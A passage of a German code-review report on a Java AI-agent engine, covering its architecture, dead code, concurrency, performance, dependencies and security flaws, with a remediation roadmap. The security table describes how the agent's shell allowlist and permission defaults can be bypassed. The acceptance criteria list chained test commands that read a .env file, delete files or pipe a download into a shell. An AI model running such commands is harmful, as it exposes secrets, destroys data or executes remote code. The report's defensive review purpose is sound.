**Beleg:** `runtime/memory/RetrievalService.java:35-45`

Jeder neue Query-Text lädt den gesamten Fact-Bestand (bis 10.000), bildet
BM25 über alle Dokumente und cached nur pro Query/Store-Version. Bei großen
MemoryStores ist das ein Full-Scan pro Prompt.

**Empfehlung:** Pagination/Limit aus dem Store, Token-Budget berücksichtigen,
Inverted Index oder Store-seitige Suche.

#### P1-30: `new SecureRandom()` pro ID-Erzeugung

**Beleg:** 13 Klassen in `core/model`, z. B. `SessionId.java:29,38`,
`MessageId.java:19`, `CallId.java:19`

Jede Nachricht, jeder Tool-Call und jede PermissionRequest erzeugt einen neuen
`SecureRandom`. Das ist teuer und unnötig; die ID-Klassen sind zudem fast
identische Kopien.

**Empfehlung:** Ein statisches, thread-sicheres `SecureRandom` oder eine
gemeinsame `OpaqueId`-Basis; wo keine Unvorhersagbarkeit nötig ist,
`ThreadLocalRandom`.

---

## 4. Architektur und Design

### 4.1 God Classes und Overload-Explosion

| Klasse | Größe | Problem |
|---|---:|---|
| `runtime/QocEngine.java` | 2.060 Zeilen, ca. 81 Methoden | 8 `create`-Overloads, 26-Parameter-Konstruktor, 9-Parameter-`runPrompt`, 8-Komponenten-`ExecutionOverrides`, 585 voll qualifizierte Referenzen |
| `runtime/step/Step.java` | 336 Zeilen, `run` 231 Zeilen | 5 `run`-Overloads, parallele/sequentielle Tool-Ausführung dupliziert |
| `runtime/context/ContextBuilder.java` | 534 Zeilen | 5 Konstruktoren, 5 `prepare`-Overloads, doppelter `PromptLoader`-Import |
| `workflow-runner/.../DefaultNodeDispatcher.java` | 2.857 Zeilen | 87 Methoden, viele Node-Handler-Familien in einer Klasse |
| `workflow-runner/.../WorkflowExecutor.java` | 551 Zeilen | Run-/Resume-/Recovery-Logik in einer Klasse |

**Empfehlung:** `EngineDependencies`/`EngineBuilder` einführen, `create` auf
eine öffentliche Variante reduzieren, `runPrompt` in einen `TurnRunner`
zerlegen, `Object workflowContext` durch ein typsicheres
`WorkflowContext`-Interface ersetzen (`QocEngine.java:1107`, `1122`).

### 4.2 API-Oberfläche

- 433 öffentliche Top-Level-Typen, kein `module-info.java`, keine klare
  Trennung „API“ vs. „intern“. Für eine Bibliothek ist das eine hohe
  Erweiterungs-/Kompatibilitätslast.
- Viele `core.model`-Typen (78) sind öffentlich, obwohl sie nur intern
  gebraucht werden.
- `Option` statt `java.util.Optional` ist eine bewusste Konvention und
  funktioniert; sie sollte aber konsequent dokumentiert bleiben.

### 4.3 Fehlermodell

- `EngineResult` ist ein 10-Komponenten-Record mit booleschen
  Flag-Kombinationen (`failed`, `retryable`, `paused`). Ungültige Kombinationen
  sind konstruierbar. Ein sealed `EngineResult` (`Completed`, `Failed`,
  `Paused`, `Cancelled`, `Busy`) würde Invarianten erzwingen.
- `StepResult` ist sealed, wird in `runPrompt` aber mit langen
  `instanceof`-Ketten verarbeitet. Ein exhaustives `switch`-Pattern ist
  compiler-geprüft und kürzer.
- `DefaultErrorClassifier` nutzt String-Matching (`„429“, „timeout“,
  „syntax“`) und ist im Engine-Loop **gar nicht verdrahtet**
  (`QocEngine.errorClassifier` tot). Die strukturelle `classifyFailureKind`
  ist besser; den alten Classifier entfernen oder nur für externe Hosts
  behalten.

### 4.4 Logging und Observability

- 21 Dateien nutzen `java.util.logging`, 2 Dateien `org.slf4j`
  (`SystemOneHttpClient`, `TypeSafeDecisionAdapter`). `slf4j-api` ist im
  Engine-POM **nicht deklariert**, sondern kommt transitiv über A2A
  (`dependency:analyze`: used undeclared `org.slf4j:slf4j-api:1.7.32`).
- Viele `catch (RuntimeException ignored) {}` ohne Log (siehe P1-3). Für eine
  Engine, die von einem Agenten betrieben wird, ist strukturiertes Logging
  Pflicht.
- Gemischte Sprachen in Fehlermeldungen/Prompts: „Unvollstaendig“,
  „(kein Ergebnis)“, deutsche Prompt-Texte, englische Tool-Beschreibungen.
  Kein Bug, aber uneinheitlich.

### 4.5 Konfigurations- und Namensduplikate

- `QocEngine.EngineConfig`/`AgentConfig` und
  `quarkus/.../EngineConfig`/`AgentConfig` heißen gleich, sind aber
  unterschiedliche Typen.
- `QocEngine.AgentConfig` enthält Felder, die im Core nicht gelesen werden
  (`jsonOutput`, `dataPolicyRules`, `temperature`, `topP`, `model`).
- `CompactionService` verlangt im Konstruktor ein `Journal`, benutzt es aber
  nicht (`CompactionService.java:54-78`).
- `OutputBudget`-Javadoc sagt `256_000`, der Code nutzt
  `OUTPUT_CEILING = 512_000` (`OutputBudget.java:12-16`).

---

## 5. Dead Code und Duplikate

### 5.1 Toter Produktionscode (kein Aufrufer außer Tests/eigenen Dateien)

| Bereich | Klassen | Beleg |
|---|---|---|
| Sandbox-Paket | `adapter/sandbox`: `SandboxConfig`, `SandboxedFileSystem`, `EgressProxy`, `SandboxLifecycle`, `SandboxReconciler`, `SandboxedProcessRunner` | Nur self/test-Referenzen; produktiv wird `adapter/process/SandboxedProcessRunner` genutzt (`Engine.java:3454`). Paket-Coverage 47,2 %, 376 missed Instructions. |
| SSH | `adapter/ssh/MinaSshRemoteShell`, `runtime/tool/remote/RemoteTool`, `core/port/world/RemoteShell` | 0 `main`-Referenzen; `MinaSshRemoteShell` 0 % Coverage (581 missed). `sshd-core`/`sshd-sftp` sind trotzdem Compile-Dependencies. |
| Memory-Runtime | `MemoryImporter`, `MemoryStalenessChecker`, `ExtractionService` | Nur Test-Referenzen; keine Produktionsverdrahtung. |
| Context/Compaction | `CompactionStrategies` | Nur eigene Datei/Test. |
| Stores | `SqlStores`, `SqliteStores`, `MemoryStores`, `SqlPendingApprovalStore`, `MemoryBudget`, `ToolFactory` | 0 `main`-Referenzen; `StorageFactory` instanziiert die konkreten Stores direkt. |
| Modelle/Ports | `RetiredFact`, `QuestionStore` | 0 Referenzen. |
| Recovery | `runtime/execution/Recovery` | Kein `new Recovery(...)` im Repo; `QocEngine.recover()` hat eigene Logik. |
| Guardrail | `BuiltInGuardrails.PATH_GUARD` | Explizit ein No-op-Marker (`BuiltInGuardrails.java:96-104`). |
| Kleine Methoden | `Schema.longg`, `Schema.boolean_`, `StreamValidator.requireCall`, `A2ATool.joinResults` | Keine Aufrufer. |
| Felder | `QocEngine.errorClassifier`, `QocEngine.toolDeps`, `QocEngine.toolContributors` | Zugewiesen, nie gelesen. `errorClassifier` wird durch `classifyFailureKind` ersetzt. |

**Wichtig:** Einige dieser Klassen haben eigene Tests, z. B.
`MemoryStalenessCheckerTest`. Das ist genau das Muster aus
`.ai/memory/LESSONS_LEARNED.md`: „Tests grün“ ist kein Beweis für
Produktionsverdrahtung. Entweder verdrahten oder löschen; nicht als scheinbare
Feature-Fläche behalten.

### 5.2 Duplikate

- **Zwei SandboxedProcessRunner** mit unterschiedlicher Semantik:
  `adapter/process` (bwrap) vs. `adapter/sandbox` (podman/local). Nur einer ist
  verdrahtet.
- **PII-Redaction doppelt**: `PiiRedactionHook` (Model-Boundary) und
  `BuiltInGuardrails.PII_REDACTION` (Tool-Output) mit unterschiedlichen Regexen
  und Ersetzungen. Das kann zu inkonsistenter Redaktion führen.
- **13 ID-Klassen** (`AgentId`, `CallId`, `MessageId`, `SessionId`, …) sind
  fast identische Kopien mit jeweils `new SecureRandom()` pro Aufruf. Das ist
  Boilerplate **und** Performance.
- **`SqlStores`/`SqliteStores`/`MemoryStores`** duplizieren die Auswahl aus
  `StorageFactory`, werden aber nicht genutzt.
- **`ContextBuilder.prepare`** wird an 8 Stellen in `runPrompt` nahezu
  identisch aufgebaut.
- **Assistant-Persistenz** existiert zweimal (normaler Abschluss vs.
  erzwungener Abschluss).
- **Drei Egress-/URL-Prüfungen** mit unterschiedlicher Semantik: `UrlSafety`,
  `A2AEgress`, `DefaultPreflightChecker`.
- **Zwei Config-Records mit gleichem Namen**: `QocEngine.EngineConfig`/
  `AgentConfig` und `quarkus...EngineConfig`/`AgentConfig`.

---

## 6. Weitere Korrektheits- und Fehlerquellen

### 6.1 Persistenz und Datenintegrität

- **`QocEngine.deleteSession`** löscht nur den SessionStore
  (`QocEngine.java:863-867`). Journal, ToolOutputs, HumanTasks,
  PendingApprovals bleiben im Embedded-Betrieb zurück. Host nutzt
  `SessionRetention` und löscht das Journal-Aggregat; ToolOutputs werden nur
  per `sweep` bereinigt.
- **`compactSessionToResult`** schluckt Fehler von `deleteFrom` und `insert`
  (`QocEngine.java:831-848`). Bei einem Store-Fehler bleibt der alte Verlauf
  stehen und der neue Eintrag wird zusätzlich angehängt.
- **`QocEngine.runPrompt`** ruft `stores.sessions().info(session).orElseThrow()`
  (`1248`) ohne sprechende Meldung; eine fehlende Session endet als generischer
  `NoSuchElementException`-Text.
- **`AbstractJdbcSessions.delete`** löscht `event`/`event_sequence` nicht
  selbst; das macht nur der Host über `SessionRetention`. Andere Aufrufer von
  `QocEngine.deleteSession` haben keinen Cascade.

### 6.2 Concurrency

- **`Coordinator.run`** hat kein `try/finally` um `runner.run`/`journal.append`
  (`runtime/execution/Coordinator.java:84-101`). Wirft der Runner oder das
  Journal, bleiben `active`-Eintrag und Claim stehen.
- **`McpServerManager.servers`** ist ein `LinkedHashMap`
  (`McpServerManager.java:24`) ohne Synchronisation; `add`, `reload`, `status`,
  `resources` können parallel aus HTTP-Threads und Tool-Calls laufen.
- **`PermissionEngine.agentAskModes`** ist ein `HashMap`
  (`PermissionEngine.java:48`), das über `registerAgentAskMode` mutiert und
  parallel gelesen wird. Mindestens `ConcurrentHashMap`.
- **`SubagentTool.executeBatchParallel`** bricht bei `InterruptedException` ab,
  ohne die Futures zu canceln (`SubagentTool.java:241-253`). Die Tasks können
  weiterlaufen und doppelte Subagent-Arbeit erzeugen.
- **`BackgroundTasks`** hat keine Größen-/TTL-Begrenzung; abgeschlossene Tasks
  bleiben bis `closeSession`/`closeAll` im `ConcurrentHashMap`.
- **`Step`/`ToolRuntime`** nutzen statische `ExecutorService`-Instanzen ohne
  Lifecycle (`Step.java:41`, `ToolRuntime.java:38`).

### 6.3 Tools und Dateisystem

- **`WriteTool`** schreibt direkt in die Zieldatei (`WriteTool.java:73-78`).
  Ein Crash mitten im Schreiben hinterlässt eine korrupte Datei. Besser:
  Temp-Datei + `Files.move(..., ATOMIC_MOVE)`.
- **`EditTool`** ist read-modify-write ohne Lock (`EditTool.java:67-76`). Zwei
  parallele Edits an derselben Datei können den ersten Edit verlieren.
- **`ReadTool`** materialisiert alle Zeilen (`textPage`), auch wenn nur 2.000
  Zeilen angezeigt werden.
- **`NioFileSystem.search`** legt `Arrays.asList(lines)` **innerhalb der
  Treffer-Schleife** an (`NioFileSystem.java:246`) und hält bis zu 1 Mio.
  Kandidaten im `TreeSet`. Bei großen Repos ist das speicherintensiv.
- **`ToolRuntime`** prüft zuerst den Result-Cache und danach die Permission
  (`ToolRuntime.java:104-120`). Bei einem Replay mit geänderter Policy kann ein
  gecachtes erlaubtes Ergebnis eine neue Denial-Regel umgehen.
- **`ToolRuntime`** behandelt `subagent`, `task`, `question` über hardcodierte
  Tool-Namen als „long running“ (`123-127`). Neue langlaufende Tools bekommen
  ungewollt den 30-s-Timeout.
- **`ReadTool.failure(...)`** ist die globale Failure-Factory für 69 Aufrufe in
  Shell, Process, Subagent, MCP, Web, Remote, Undo usw. Das ist eine zufällige
  Kopplung an ein Dateisystem-Tool; besser `ToolResults.failure(name, message)`
  im Core.

### 6.4 JSON, Codec, Parsing

- **`Json.Parser`** hat keine Tiefenbegrenzung (`core/json/Json.java:209-330`).
  Ein tief verschachteltes Provider-/Tool-Payload kann `StackOverflowError`
  auslösen. Gleiches gilt für `Json.encode` und `ContractCodec`.
- **`ContractCodec`** ermittelt Reflection-Metadaten pro Aufruf neu
  (`getRecordComponents`, `getDeclaredConstructor`, `getMethod("value")`,
  `Class.forName`). Bei Journal-Replay und jedem Event-Encode ist das teuer.
- **`EventCodec.upgrade`** hat keinen echten Upgrade-Pfad: Version != 1 wird
  abgelehnt (`core/event/EventCodec.java:112-120`). Ein späteres
  Event-Schema-Update führt beim Lesen zum Skip der Events
  (`AbstractJdbcJournal` loggt und überspringt). Das ist ein Datenverlustrisiko
  bei Migrationen.
- **`ConversationFolding.toolContentText`** fügt Tool-Ergebnisse mit dem
  **Literal** `"\\n"` zusammen (`ConversationFolding.java:96,99,102`) statt mit
  `'\n'`. Das verschlechtert Prompt-Formatierung und Token-Schätzung.

### 6.5 Compaction

- **`Compaction`** nutzt ein **prozessweites** `AtomicBoolean running`
  (`runtime/compaction/Compaction.java:27-38`). Nur eine Session kann
  gleichzeitig kompaktieren; andere erhalten `AlreadyInProgress`.
- **`QocEngine`** ignoriert das Ergebnis des proaktiven `compact`-Aufrufs
  (`QocEngine.java:1397-1407`). Bei `AlreadyInProgress` wird der zu große
  Kontext trotzdem gesendet. Das kann in reaktive Overflow-Schleifen führen.
- **`CompactionService`** verlangt im Konstruktor ein `Journal`, benutzt es
  aber nicht (`CompactionService.java:54-78`). Entweder entfernen oder
  tatsächlich für Audit-Events nutzen.

### 6.6 Context und Verify

- **Answerability-Check ist tot**: `ContextBuilder.prepare` prüft `step == 0`
  (`ContextBuilder.java:430`), aber `QocEngine` startet bei `stepNo = 1`
  (`QocEngine.java:1285`) und der Host ruft `prepare(..., 1)` auf
  (`Engine.java:1703`). Der Decision-Model-Block wird im Produktionspfad nie
  angehängt.
- **`verify-on-stop`-Feedback** wird nur live gestreamt, nicht persistiert
  (siehe P1-10).
- **`OutputBudget`-Javadoc** sagt `256_000`, der Code nutzt
  `OUTPUT_CEILING = 512_000` (`OutputBudget.java:12-16`). Dokumentation und
  Verhalten driften.

---

## 7. Sicherheit

| Thema | Befund | Beleg |
|---|---|---|
| Shell-Allowlist | Substring-Match erlaubt beliebige Kommandos mit „cat/ls/git …“ | `ContextBuilder.java:66-73`, `PermissionRules.java:112-124` |
| Permission-YAML | `load` fängt **alle** Exceptions und fällt auf Hardcoded-Defaults zurück; unbekannter `effect` wird `ALLOW` | `PermissionDefaultsLoader.java:24-30`, `60` |
| YAML-Parser | `new Yaml()` statt `SafeConstructor`; externe Config kann Global Tags enthalten | `PermissionDefaultsLoader.java:27`, `GuardrailRulesLoader.java:28` |
| SSRF `UrlSafety` | Prüft nur literale Hosts/IPs; keine DNS-Auflösung; `fc`/`fd` blockt auch normale Hostnamen; Dezimal-/Hex-IPs nicht abgedeckt | `engine-addon-web/.../UrlSafety.java:26-58` |
| A2A-Egress | Default-open, wenn Allowlists leer sind; keine Loopback-/Metadata-Sperre | `runtime/tool/a2a/A2AEgress.java:12-32` |
| Webhook-JSON | Slack/Telegram interpolieren `message` unescaped; generischer Pfad escaped Quotes falsch (`\\"`) → invalides JSON/Payload-Injection | `WebhookAlerter.java:70-84` |
| Tool-Token | `validate` prüft Signatur + `exp`, aber nicht `tool`, `sessionId`, `scopes`; ein Token gilt für alle Tools/Sessions | `HmacToolTokenService.java:59-77` |
| `PATH_GUARD` | Guardrail ist ein No-op; wer sie aktiviert, erwartet vergebens Schutz | `BuiltInGuardrails.java:96-104` |
| SecureRest | Sendet Principal/OIDC-Token an beliebige öffentliche URL, sofern `UrlSafety` sie zulässt | `SecureRestTool.java:50-81` |
| Standalone-Engine | `QocEngine.create` nutzt einen No-op-PermissionGate (`request -> {}`); Least-Privilege filtert nur die Tool-Liste, nicht die Ausführung | `QocEngine.java:596-598`, `649-657` |

**Positive Security-Findings:** `FileAccess.realPath` löst Symlinks auf und
verhindert `..`-Escapes; `JdkProcessRunner` reicht nur eine
Environment-Allowlist an Child-Prozesse weiter; `ShellTool` prüft
`external_directory`; HTTP-Transport folgt standardmäßig keinen Redirects.

---

## 8. Performance und Skalierung

1. **`new SecureRandom()` pro ID-Erzeugung** in 13 Klassen (`SessionId`,
   `MessageId`, `CallId`, …). Jede Nachricht, jeder Tool-Call, jede
   PermissionRequest erzeugt einen neuen Seeding-Vorgang.
2. **`ReadTool`/`GrepTool`/`GlobTool`** materialisieren große
   Dateien/Verzeichnisse; `NioFileSystem.search` hält bis zu 1 Mio. Treffer.
3. **`ContractCodec`** ohne Reflection-Cache; jeder Event-/Message-Encode ist
   teuer.
4. **`Wildcard.match`** kompiliert bei jeder Permission-Prüfung einen neuen
   `Pattern` (`Wildcard.java:52`). Bei Skill-Filterung und Tool-Permissions pro
   Turn messbar.
5. **`RetrievalService.retrieve`** lädt bis zu 10.000 Facts pro Memory-Block
   (`RetrievalService.java:35`), bildet BM25 über alle Dokumente und cached nur
   pro Query/Store-Version.
6. **`SystemOneHttpClient`** baut pro Versuch einen neuen `HttpClient`
   (`SystemOneHttpClient.java:45`), inklusive TLS-Handshake und
   Connection-Pool-Aufbau.
7. **`WebhookAlerter`** sendet synchron mit 10-s-Timeout im Fehlerpfad
   (`WebhookAlerter.java:56-65`). Das blockiert den Turn und verzögert Retries.
8. **`DefaultPreflightChecker`** macht DNS/HTTP-Checks synchron vor dem Prompt;
   gecacht, aber der erste Turn zahlt die Latenz.
9. **`Compaction`** globaler Lock verhindert parallele Compaction über
   Sessions.
10. **`Step`/`HttpProviderAdapter`** puffern die komplette Antwort, bevor
    Textdeltas verarbeitet werden (siehe P1-8).
11. **MCP-Polling** mit `Thread.sleep(10)` und `output().split("\n")` ist
    O(n²) über die Ausgabegröße; ein Reader-Thread mit Blocking-Queue ist
    linear.

---

## 9. Build, Tests und Dependencies

### 9.1 Coverage-Gate

- Gesamt: **58.430 / 72.993** Instruktionen = **80,05 %**. Das Gate verlangt
  0,80. Jede neue ungetestete Klasse kann den Build rot machen.
- `QocEngine`: **50,1 %** (2.202 missed / 2.209 covered), **118 von 162
  Methoden ohne Coverage**.
- Weitere schwache Klassen: `ContextBuilder` 64,9 %, `McpStdioClient` 23,6 %,
  `SqliteSessions` 12,2 %, `GuardrailRegistry` 18,7 %,
  `SandboxedProcessRunner` 28–30 %, `MinaSshRemoteShell` 0 %.

**Empfehlung:** Per-Package-/Per-Class-Coverage-Floors statt nur Bundle:
`QocEngine` mind. 70 %, `ContextBuilder` mind. 75 %, MCP/Adapter ggf.
ausnehmen. Mutationstests für `PermissionRules`, `ClaimStore`,
`CompactionWindow`, `EngineResult`-Mapping.

### 9.2 Dependencies

`mvn dependency:analyze` meldet:

**Used undeclared:**

- `org.slf4j:slf4j-api:1.7.32` (compile)
- `org.a2aproject.sdk:a2a-java-sdk-client-transport-jsonrpc`
- `org.a2aproject.sdk:a2a-java-sdk-client-transport-spi`
- `org.a2aproject.sdk:a2a-java-sdk-jsonrpc-common`
- `org.a2aproject.sdk:a2a-java-sdk-spec`
- `org.apache.sshd:sshd-common`
- `org.junit.jupiter:junit-jupiter-api`, `-params` (test)
- `com.tngtech.archunit:archunit`, `archunit-junit5-api` (test)

**Unused declared:**

- `org.a2aproject.sdk:a2a-java-sdk-client-transport-grpc`
- `org.flywaydb:flyway-database-postgresql` (test)
- `org.junit.jupiter:junit-jupiter` (Aggregator, test)
- `com.tngtech.archunit:archunit-junit5` (Aggregator, test)

Bitte prüfen, ob die als „unused“ gemeldeten A2A-/Flyway-Abhängigkeiten
reflektiv oder zur Laufzeit benötigt werden. `slf4j-api` sollte explizit
deklariert oder durchgängig durch JUL ersetzt werden.

Weitere Dependency-Probleme:

- `engine/pom.xml` deklariert `a2a-java-sdk-client`, `sshd-core`,
  `sshd-sftp` und `snakeyaml` als Compile-Dependencies. A2A/SSH sind große,
  spezialisierte Familien, die eher in Addons gehören; SSH ist zudem produktiv
  tot. `engine` ist damit kein schlanker SPI-Kernel mehr.
- `workflow-runner/pom.xml` deklariert `javaparser-core` und
  `jackson-dataformat-yaml` **doppelt** (Zeilen 43/57 und 50/64). Maven warnt
  zurecht; das sollte bereinigt werden.
- Es gibt keine zentrale `dependencyManagement`/BOM im Parent; JUnit 5.11.4,
  AssertJ 3.27.3, maven-jar-plugin 3.4.2 usw. werden in vielen Modul-POMs
  wiederholt. Das führt langfristig zu Versionsdrift.
- Kein `maven-enforcer-plugin`, kein Checkstyle/SpotBugs/ErrorProne. ArchUnit
  ist gut, deckt aber keine Nebenläufigkeit, keine Nullability, keine
  Performance und keine Security-Antipatterns ab.

### 9.3 Test- und Build-Hygiene

- Die 9 übersprungenen Engine-Tests sind vermutlich Docker-/Testcontainers-
  abhängig; SQL-/Postgres-Pfade sind damit nicht in jedem Lauf verifiziert.
- `quarkus` hat 23 skipped Tests; die Aussage „grün“ bezieht sich nur auf die
  ausgeführten Tests.
- Die vorhandenen Reports sind vom 2026-12-04 22:18; der HEAD-Commit
  `7b8a38d8` ist ein reiner Docs-Commit danach. Die Zahlen sind daher plausibel
  aktuell, aber kein Ersatz für ein frisches `mvn verify`.

---

## 10. Was gut ist

1. **Klare Schichtung:** `core` → `contract`/`event` → `eval` → `runtime` →
   `adapter`, mechanisch durch ArchUnit geschützt. `core.wiring` hat eine
   eigene Regel gegen Runtime-/Adapter-Abhängigkeiten.
2. **Explizite Domänenmodelle:** `SessionId`, `AgentId`, `CallId`,
   `TokenCount`, `Money`, `Option<T>`, `Result<T>` statt Primitive/`null`.
3. **Sealed Types und Records:** `StepResult`, `ToolOutcome`,
   `CompactionResult`, `SessionEvent` machen Varianten explizit.
4. **Fehlerkanäle:** `Aborted` (deliberate stop), `Defect`
   (Invariantenverletzung), `StoreFailure` (Persistenz) sind getrennt.
5. **Idempotenz/Traceability:** Append-only Journal, `ToolResultCache`,
   rotierender LLM-Trace.
6. **Testbasis:** 1.360 Engine-Tests, 443 Workflow-Tests, 174 Quarkus-Tests;
   die Kern-Domäne ist gut abgedeckt.
7. **Addon-SPI:** `ToolContributor`, `NodeContributor`, `GuardrailContributor`
   über `ServiceLoader`; native-Image-Reflection-Config vorhanden.
8. **Security-Bausteine:** `FileAccess.realPath` gegen Symlink-Escapes,
   Environment-Allowlist in `JdkProcessRunner`, `external_directory`-Check in
   `ShellTool`.
9. **Dokumentationsdisziplin:** `.ai/FACTS.md`, `.ai/ARCHITECTURE.md`,
   `.ai/memory/LESSONS_LEARNED.md` und die Spec-Struktur sind eine gute Basis
   für nachvollziehbare Entscheidungen.

---

## 11. Empfohlene Roadmap

### Phase 0 – Sicherheit und Datenintegrität (P0, ca. 1–2 Tage)

1. **Shell-Allowlist entfernen/ersetzen**; Tests für Bypass-Kommandos.
2. **Claim-Lifecycle** auf ein einziges `finally` reduzieren; Parallel-Test.
3. **Fehlerklassifikation** in `runPrompt`: `Defect`/Programmierfehler nicht
   retryable; `StoreFailure`/Transport transient.
4. **`ReadTool`** Größenprüfung + Streaming.
5. **Permission-YAML** fail-closed, `SafeConstructor`, unbekannter Effect →
   `DENY`, Fehler loggen.
6. **MCP-stdio** serialisieren und Request-IDs korrelieren.
7. **Session-Move** persistieren; Test über neue Engine-Instanz.
8. **Finalen Assistant-Turn** nur mit finalem Text speichern.
9. **`compactSessionToResult`** Fallback-IDs korrigieren.
10. **Recovery** auf `isActive()` und fail-closed bei Journal-Fehlern
    umstellen.

**Akzeptanzkriterien Phase 0:**

- `cat .env`, `ls; rm -rf .`, `git status && curl ... | sh` werden nicht
  automatisch erlaubt.
- Zwei parallele `runPrompt`-Aufrufe auf derselben Session: genau einer läuft,
  der andere erhält `BUSY`/failed.
- Ein absichtlich geworfener `Defect` liefert `retryable=false`.
- `read` einer 100-MB-Datei liefert eine begrenzte Antwort ohne OOM.
- Ein korruptes Permission-YAML verhindert den Start oder loggt einen Fehler
  und fällt nicht still auf Allow-Regeln zurück.
- Ein MCP-Server mit zwei parallelen Tool-Calls liefert beide korrekten
  Ergebnisse.
- Session-Move überlebt einen Neustart.
- Ein dreistufiger Turn speichert den finalen Text nicht doppelt.

### Phase 1 – QocEngine entkoppeln (P1, ca. 3–5 Tage)

1. `PromptTurn`/`TurnPersistence`/`ResilienceLoop`/`CompactionCoordinator`
   extrahieren.
2. `EngineDependencies`/Builder; `create`-Overloads reduzieren.
3. `EngineResult` als sealed Typ; `StepResult` mit `switch` verarbeiten.
4. `AgentConfig` bereinigen: `model`, `temperature`, `topP`, `jsonOutput`,
   `dataPolicyRules` entweder verdrahten oder entfernen.
5. `resolveAgentConfig` aktualisierbar machen (Reload/Version).
6. `workflowContext: Object` durch ein Interface ersetzen.
7. `ContextBuilder`-Overloads auf einen `PrepareRequest`-Record konsolidieren.
8. `DefaultNodeDispatcher` in Node-Handler-Familien aufteilen
   (workflow-runner).

**Akzeptanzkriterien Phase 1:**

- `runPrompt` < 150 Zeilen, Komplexität < 20.
- `QocEngine` < 800 Zeilen; keine `public`-mutable Felder.
- `create`-Overloads auf eine öffentliche Variante reduziert; ein
  `EngineDependencies`-Record.
- Agent-Temperatur/Top-P/Model wirken nachweislich im Request.
- `EngineResult`-Zustände sind nicht als ungültige Kombination konstruierbar.

### Phase 2 – Dead Code, Performance, Streaming (P1/P2, ca. 1 Woche)

1. `adapter/sandbox` entweder als echten Modus verdrahten oder löschen.
2. SSH/A2A in Addons verschieben oder entfernen; `sshd`-Dependencies
   streichen.
3. `MemoryImporter`, `MemoryStalenessChecker`, `ExtractionService`,
   `CompactionStrategies`, `Recovery`, `*Stores`-Leichen löschen.
4. `errorClassifier`/`toolDeps`/`toolContributors`-Felder entfernen.
5. `SecureRandom` zentralisieren; ID-Boilerplate durch eine gemeinsame
   `OpaqueId`-Basis ersetzen.
6. `ContractCodec`-Metadaten cachen; `Wildcard`-Patterns cachen.
7. MCP-Polling durch Reader-Thread/Queue ersetzen.
8. Echtes Streaming oder Live-Sink-Semantik ehrlich umbenennen.
9. Compaction-Lock pro Session; Ergebnis von `compact` auswerten.
10. `RetrievalService` paginieren/tokenbudgetieren; `SystemOneHttpClient`
    wiederverwenden.

**Akzeptanzkriterien Phase 2:**

- Keine Produktionsklasse ohne Aufrufer (Ausnahme: dokumentierte
  ServiceLoader-/Reflection-API).
- `mvn dependency:analyze` ohne „used undeclared“/„unused declared“-Warnungen
  (oder dokumentierte Ausnahmen).
- MCP-Call-Latenz linear statt quadratisch.
- Live-Streaming erreicht die UI während der Modellgenerierung oder ist klar
  als Batch dokumentiert.

### Phase 3 – Qualitätsgates (P2)

1. Per-Package-/Per-Class-Coverage-Floors statt nur Bundle.
2. SpotBugs/ErrorProne + Checkstyle (FQNs, doppelte Imports, `public` mutable
   fields, leere Catches).
3. `maven-enforcer` + zentrale `dependencyManagement`.
4. `mvn dependency:analyze` als CI-Schritt.
5. Mutationstests für `PermissionRules`, `ClaimStore`, `CompactionWindow`,
   `EngineResult`-Mapping.

---

## 12. Offene Fragen und nicht verifizierte Punkte

- Es wurde **kein frisches `mvn verify`** in diesem Analyse-Lauf ausgeführt;
  die Test-/Coverage-Zahlen stammen aus den vorhandenen Reports (Engine 1.360
  Tests, 9 skipped; JaCoCo 80,05 %). Die skipped Tests können SQL-/Docker-Pfade
  betreffen.
- Dead-Code-Aussagen basieren auf Referenzsuche in `src/main`, Tests und
  Nicht-Java-Dateien. Reflection-/ServiceLoader-Nutzung wurde per
  Klassennamen-Suche geprüft; externe Nutzer der Engine-Bibliothek können
  einzelne Typen dennoch verwenden.
- `oc/` (OpenCode-Referenz) wurde nicht gelesen; die Analyse bezieht sich auf
  `qoc/engine` und die direkt angrenzenden Module.
- Produktentscheidungen, die die Priorisierung beeinflussen:
  1. Ist echtes Token-Streaming ein Muss? Dann ist P1-8 ein P1-Feature, kein
     Schönheitsfehler.
  2. Soll `adapter/sandbox` der zukünftige Container-Sandbox-Modus sein oder
     Altlast?
  3. Soll die standalone `QocEngine` Permissions durchsetzen oder bewusst
     „unsafe embedded“ bleiben?
  4. Sollen `AgentConfig.model/temperature/topP` wirken? Wenn ja, ist das ein
     akuter Feature-Bug.

---

## Anhang A – Messdaten und Reproduktion

### A.1 Testzahlen (vorhandene Surefire-Reports)

```text
engine:          1360 Tests, 0 Failures, 0 Errors, 9 Skipped
workflow-runner:  443 Tests, 0 Failures, 0 Errors, 3 Skipped
quarkus:          174 Tests, 0 Failures, 0 Errors, 23 Skipped
```

### A.2 JaCoCo

```text
Instructions: 58.430 covered / 14.563 missed = 80,05 %
QocEngine:     2.209 covered /  2.202 missed = 50,1 %
              118 von 162 Methoden ohne Coverage
```

### A.3 Nützliche Prüfkommandos

```bash
# Tests + Coverage (Engine)
cd qoc
mvn -pl engine test
mvn -pl engine verify

# Docs-Check
node docs/tools/check-docs.mjs

# Dependency-Hygiene
mvn -pl engine dependency:analyze -DskipTests

# Dead-Code-/Referenzsuche (Beispiel)
grep -rn "MinaSshRemoteShell\|MemoryImporter\|CompactionStrategies" \
  --include='*.java' engine/src/main workflow-runner/src/main quarkus/src/main
```

### A.4 Wichtige Dateien für die nächsten Schritte

| Thema | Datei |
|---|---|
| Shell-/Permission-Defaults | `engine/.../runtime/context/ContextBuilder.java` |
| Claim-/Run-Lifecycle | `engine/.../runtime/QocEngine.java` |
| Claim-Adapter | `engine/.../adapter/memory/InMemoryClaimStore.java`, `engine/.../adapter/sql/AbstractJdbcClaims.java` |
| MCP-stdio | `engine/.../runtime/tool/mcp/McpStdioClient.java`, `McpServerManager.java` |
| Read-Tool | `engine/.../runtime/tool/fs/ReadTool.java`, `adapter/fs/NioFileSystem.java` |
| SQL-Session-Upsert | `engine/.../adapter/sql/AbstractJdbcSessions.java` |
| Recovery | `engine/.../runtime/QocEngine.java`, `runtime/execution/Coordinator.java`, `runtime/execution/Recovery.java` |
| Permission-YAML | `engine/.../runtime/context/PermissionDefaultsLoader.java` |
| Webhook | `engine/.../runtime/resilience/WebhookAlerter.java` |
| URL-Safety | `engine-addon-web/.../runtime/tool/web/UrlSafety.java` |
| Streaming | `engine/.../runtime/step/Step.java`, `engine/.../runtime/provider/client/HttpProviderAdapter.java` |
| Agent-Config | `engine/.../runtime/QocEngine.java`, `engine/.../runtime/context/ContextBuilder.java` |
| Build/Dependencies | `engine/pom.xml`, `pom.xml`, `workflow-runner/pom.xml` |

---

